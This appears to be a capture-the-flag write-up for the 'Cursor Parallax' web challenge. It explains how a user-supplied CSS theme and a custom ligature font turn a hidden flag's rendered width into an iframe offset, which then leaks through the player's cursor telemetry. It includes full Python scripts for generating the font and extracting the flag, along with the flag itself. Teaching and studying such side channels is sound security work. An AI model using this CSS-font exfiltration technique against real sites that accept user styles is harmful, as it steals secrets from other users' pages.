# Cursor Parallax — web (id 69, dynamic)

> our editorial team swears the review workspace is airtight
> they took the scripting out and blocked every outbound request, so what is left to go wrong

**Author:** opxp
**Type:** dynamic (two origins: studio and player)
**URLs:**
- https://web-cursor-parallax.challenges.bsides.shellmates.club
- https://player-web-cursor-parallax.challenges.bsides.shellmates.club
**File:** `dist.zip` (full application source)

The "Atlas Studio" app lets users create videos, upload assets, define a CSS theme and request an editorial review. For each request, a Playwright bot opens the moderation page with an `atlas_reviewer` cookie, renders an iframe of the player and interacts with the page. The description emphasizes two protections: scripts are blocked by CSP and outbound requests are forbidden. Yet one channel remains: the user-controlled theme CSS and the player's legitimate telemetry.

## Where the flag lives and what we control

In `app/app.py`, the route `/moderation/<job_id>` renders `templates/moderation.html` with `flag=FLAG`. The template places the flag directly as text inside `.audit-mark`:

```html
<aside class="review-audit">
  <div class="audit-inner">
    <span class="audit-label">Audit reference</span>
    <span class="audit-mark">{{flag}}</span>
    <span class="audit-note">For internal review</span>
  </div>
</aside>
```

The moderation page loads two stylesheets:

```html
<link rel="stylesheet" href="/static/moderation.css">
<link rel="stylesheet" href="/assets/theme/{{video.id}}.css">
```

The second one is the arbitrary CSS theme the video creator can store via `POST /studio/videos/<id>/theme`. The moderation CSP blocks scripts and outbound connections:

```text
default-src 'none'; script-src 'none'; style-src 'self'; font-src 'self';
img-src 'self'; connect-src 'none'; ... frame-src http://player:8001;
```

But `style-src 'self'` and `font-src 'self'` still allow resources from the studio origin. We can therefore load our own fonts via `@font-face` from `/assets/<video_id>/...` without violating the CSP.

## The leak channel: the cursor as seen by the player

The bot opens the moderation page, which embeds an iframe pointing to the player (`/embed/<video_id>?ticket=...`). The player (`app/player.py`) accepts `POST /telemetry`. For a review job (`job != 'public'`), only `load` and `move` events are recorded; the others return `204` without inserting anything. The `(x, y)` coordinates of a `move` event are relative to the player iframe.

The bot's screen movements are always the same:

```python
await page.mouse.move(146, 174)
await page.mouse.move(926, 463, steps=24)
await page.mouse.move(900, 466, steps=7)
await page.mouse.click(900, 466)
```

The final `pointermove` and the click inside the iframe therefore happen at screen coordinates `(900, 466)`. If the iframe is shifted horizontally by `iframe_x`, the player records roughly:

```text
cursor_x ≈ 900 - iframe_x      cursor_y ≈ 466 - 324.5 = 142
```

These events can then be read by the video owner via the CSV export `GET /api/studio/videos/<id>/events.csv?job=<job_id>`. That is our output channel: no outbound request is needed, we just read back the legitimate analytics of our own video.

## Turning a text property into an iframe position

Why can the theme move the iframe based on the flag? In the original layout, `.review-workspace` is a flex container and `.review-audit`, which holds the flag, is a flex item with `0 0 auto`. Its width is therefore determined by its content, and the iframe comes right after it. By changing the font used by `.audit-mark`, we get to choose the rendered width of the flag. This turns a property of the secret text — the character following a known prefix — into a pixel width, then into an iframe position, then into a cursor coordinate readable in our analytics CSV.

The measurement relies on OpenType ligatures. We generate a custom TTF with the following properties:

- all base glyphs (`a`..`z`, `0`..`9`, `_`, `{`, `}`) have zero advance width;
- for a known prefix `P` and each of the 38 candidate characters `c` (`a-z`, `0-9`, `_`, `}`), we define an OpenType ligature `P+c → lig_i`;
- glyph `lig_i` has an advance width of `20 + 12*i` pixels at `font-size: 16px`.

Thus, for the real flag starting with `shellmates{...}`, only the ligature matching the actual next character fires. The total width of `.audit-mark` becomes exactly `20 + 12*i` pixels, since the other characters have zero advance. The theme submitted for the review is:

```css
.review-audit { padding-left: 260px !important; }
.audit-inner { padding-right: 0 !important; }
.audit-label, .audit-note { display: none !important; }
.audit-mark { font-family: LeakFont !important; font-size: 16px !important; white-space: nowrap !important; }
```

With the geometry measured in Chromium (1280×800 viewport), we get:

```text
iframe_x = 336 + flag_width
cursor_x = 900 - iframe_x = 564 - (20 + 12*i) = 544 - 12*i
```

Each review therefore yields an integer `i`. We append `CANDS[i]` to the known prefix, regenerate the font for the new prefix, and repeat until we hit `}`.

## The review loop

Two scripts are enough. `challenges/web/cursor-parallax/make_leak_font.py` builds the TTF with OpenType ligatures using `fontTools` and `feaLib`; `challenges/web/cursor-parallax/cursor_solve.py` logs into the studio, creates or reuses the video, uploads `probe.ttf` at each step, submits a review, waits for the job to finish, reads the telemetry CSV and decodes the character.

The flow for one review is:

1. `build(prefix, CANDS, "probe.ttf")` generates the font for the current prefix.
2. `POST /studio/videos/<id>/assets` (multipart) replaces `probe.ttf`.
3. `POST /studio/videos/<id>/submit` creates a review job.
4. The script waits for `status == "done"` via `GET /api/studio/videos/<id>/reviews`.
5. `GET /api/studio/videos/<id>/events.csv?job=<job>` returns the events; the click's `move` event has a `cursor_x` in `{544 - 12*i}`.
6. We compute `i = round((544 - x) / 12)` to get the next character.

A snippet of real output shows the progression:

```text
[*] start prefix: shellmates{
    x=316 y=142 -> index 19 -> 't'
    x=460 y=142 -> index 7  -> 'h'
    x=196 y=142 -> index 29 -> '3'
    x=112 y=142 -> index 36 -> '_'
    ...
    x=100 y=142 -> index 37 -> '}'
[+] FLAG: shellmates{th3_curs0r_kn0ws_th3_w4y}
```

The initial prefix `shellmates{` is known; the rest is extracted character by character. Decoding residuals are exactly zero (`(544 - x) - 12*idx = 0`), and the last review decodes `}` at index 37, closing the flag. The quota of 80 reviews per account is far more than needed for a flag around forty characters long, as long as the script retries: interactions with the bot and the API are slow and occasionally cut off by the network. The file `cursor_account.json` shipped in the folder holds the account and video id already in use.

## The font generator script

```python
#!/usr/bin/env python3
"""Generate a TTF whose total advance width encodes which candidate continues
a known prefix, via a long OpenType ligature per candidate."""
import sys
from fontTools.fontBuilder import FontBuilder
from fontTools.ttLib.tables._g_l_y_f import Glyph
from fontTools.feaLib.builder import addOpenTypeFeaturesFromString

CHARS = [chr(c) for c in range(ord('a'), ord('z')+1)] + [str(d) for d in range(10)] + ['_', '{', '}']
NAME = {c: ('g_' + c if c not in '{}' else ('g_lbrace' if c=='{' else 'g_rbrace')) for c in CHARS}

def build(prefix, candidates, path, base_px=20, step_px=12, font_px=16, upem=1000):
    glyphs = ['.notdef'] + [NAME[c] for c in CHARS]
    ligs = [f'lig_{i}' for i in range(len(candidates))]
    glyphs += ligs
    fb = FontBuilder(upem, isTTF=True)
    fb.setupGlyphOrder(glyphs)
    fb.setupCharacterMap({ord(c): NAME[c] for c in CHARS})
    glyf = {g: Glyph() for g in glyphs}
    fb.setupGlyf(glyf)
    hmtx = {g: (0, 0) for g in glyphs}
    for i, lig in enumerate(ligs):
        px = base_px + step_px * i
        units = round(px * upem / font_px)
        hmtx[lig] = (units, 0)
    fb.setupHorizontalMetrics(hmtx)
    fb.setupHorizontalHeader(ascent=800, descent=-200)
    fb.setupNameTable({'familyName': 'LeakFont', 'styleName': 'Regular',
                       'uniqueFontIdentifier': 'LeakFont-Regular',
                       'fullName': 'LeakFont Regular', 'psName': 'LeakFont-Regular',
                       'version': '1.0'})
    fb.setupOS2(sTypoAscender=800, sTypoDescender=-200, usWinAscent=800, usWinDescent=200)
    fb.setupPost()
    fb.setupMaxp()
    rules = []
    for i, cand in enumerate(candidates):
        seq = prefix + cand
        names = ' '.join(NAME[c] for c in seq)
        rules.append(f'  sub {names} by lig_{i};')
    fea = 'feature liga {\n' + '\n'.join(rules) + '\n} liga;\n'
    addOpenTypeFeaturesFromString(fb.font, fea)
    fb.save(path)
    return fea

if __name__ == '__main__':
    import base64, pathlib
    prefix = sys.argv[1]
    cands = list(sys.argv[2])
    out = sys.argv[3]
    fea = build(prefix, cands, out)
    print(f'wrote {out}: {len(cands)} candidates, prefix len {len(prefix)}')
    print(fea[:500])
```

## The complete script

```python
#!/usr/bin/env python3
"""Cursor Parallax solver.

The editorial moderation page renders the flag as text inside .audit-mark and
loads the creator's theme CSS.  CSS cannot read text, but it can load a custom
font.  We make the rendered width of the flag encode which character follows a
known prefix: each candidate continuation is replaced by a distinct-width
ligature glyph.  The iframe that frames the player sits after the audit block,
so the iframe's x offset (and therefore the relative cursor coordinate the bot
reports through player telemetry) equals a fixed base minus the flag width.
Each review leaks one more character.  No flag is submitted anywhere.
"""
import base64, csv, io, json, os, re, sys, time
import requests, urllib3
urllib3.disable_warnings()
from make_leak_font import build

HERE = os.path.dirname(os.path.abspath(__file__))
APP = os.environ.get("CP_APP") or (sys.argv[1] if len(sys.argv) > 1 else "https://web-cursor-parallax.challenges.bsides.shellmates.club")
INFO = os.environ.get("CP_INFO", os.path.join(HERE, "cursor_account.json"))
CANDS = list("abcdefghijklmnopqrstuvwxyz0123456789_}")  # 38
ALPH = list("abcdefghijklmnopqrstuvwxyz0123456789_}")

info = json.load(open(INFO))
s = requests.Session(); s.verify = False

def req(method, path, **kw):
    last = None
    for attempt in range(10):
        try:
            return s.request(method, APP + path, timeout=20, **kw)
        except Exception as exc:
            last = exc
            try:
                s.close()
            except Exception:
                pass
            time.sleep(0.4 * (attempt + 1))
    raise last

r = req("POST", "/login", data={"username": info["user"], "password": info["pass"]}, allow_redirects=False)
assert r.status_code == 303, (r.status_code, r.text[:200])
VID = info["vid"]
STATE = os.path.join(HERE, "cursor_state.json")

def set_theme():
    theme = f'''@font-face{{font-family:LeakFont;src:url('/assets/{VID}/probe.ttf') format("truetype");font-display:block;}}
.review-audit{{padding-left:260px!important;}}
.audit-inner{{padding-right:0!important;}}
.audit-label,.audit-note{{display:none!important;}}
.audit-mark{{font-family:LeakFont!important;font-size:16px!important;line-height:28px!important;white-space:nowrap!important;}}
'''
    r = req("POST", f"/studio/videos/{VID}/theme", data={"theme": theme}, allow_redirects=False)
    assert r.status_code == 303, r.status_code

def upload_font(path):
    raw = open(path, "rb").read()
    r = req("POST", f"/studio/videos/{VID}/assets",
               files=[("files", ("probe.ttf", raw, "font/ttf"))], allow_redirects=False)
    assert r.status_code == 303, (r.status_code, r.text[:300])

def submit_and_wait():
    before = {j["id"] for j in req("GET", f"/api/studio/videos/{VID}/reviews").json()["jobs"]}
    r = req("POST", f"/studio/videos/{VID}/submit", allow_redirects=False)
    assert r.status_code == 303, (r.status_code, r.text[:200])
    jid = None
    for _ in range(100):
        time.sleep(0.25)
        jobs = req("GET", f"/api/studio/videos/{VID}/reviews").json()["jobs"]
        new = [j for j in jobs if j["id"] not in before]
        if new:
            jid = new[0]["id"]
            if new[0]["status"] in ("done", "failed"):
                assert new[0]["status"] == "done", new[0]
                return jid
    raise RuntimeError("review did not finish")

def moves_for(job):
    txt = req("GET", f"/api/studio/videos/{VID}/events.csv", params={"job": job}).text
    reader = csv.DictReader(io.StringIO(txt))
    out = []
    for row in reader:
        if row["event"] == "move" and row["cursor_x"] != "":
            out.append((int(row["cursor_x"]), int(row["cursor_y"])))
    return out

set_theme()
if os.environ.get("CP_PREFIX"):
    prefix = os.environ["CP_PREFIX"]
elif os.path.exists(STATE):
    prefix = json.load(open(STATE))["prefix"]
else:
    prefix = "shellmates{"
print("[*] start prefix:", prefix, "len", len(prefix))
while not prefix.endswith("}"):
    # regenerate font for this prefix
    build(prefix, CANDS, os.path.join(HERE, "probe.ttf"))
    upload_font(os.path.join(HERE, "probe.ttf"))
    job = submit_and_wait()
    moves = moves_for(job)
    print(f"[*] prefix len {len(prefix)} job {job} moves={moves}")
    # Final click is at (900,466) -> relative (x, 142).  Pick the move closest
    # to that click y, then decode x = 544 - 12*i.
    if not moves:
        raise RuntimeError("no move event for job " + job)
    moves_sorted = sorted(moves, key=lambda xy: abs(xy[1] - 142))
    x, y = moves_sorted[0]
    idx = round((544 - x) / 12)
    if not (0 <= idx < len(CANDS)):
        raise RuntimeError(f"decoded index out of range: x={x} idx={idx} moves={moves}")
    ch = CANDS[idx]
    print(f"    x={x} y={y} -> index {idx} -> {ch!r}  residual={(544 - x) - 12*idx:+.2f}")
    prefix += ch
    json.dump({"prefix": prefix}, open(STATE, "w"))
    print("[*] flag so far:", prefix)
    if prefix.endswith("}"):
        break
    time.sleep(0.1)

print("[+] FLAG:", prefix)
open(os.path.join(HERE, "cursor_flag.txt"), "w").write(prefix + "\n")
```

## The flag

```text
shellmates{th3_curs0r_kn0ws_th3_w4y}
```
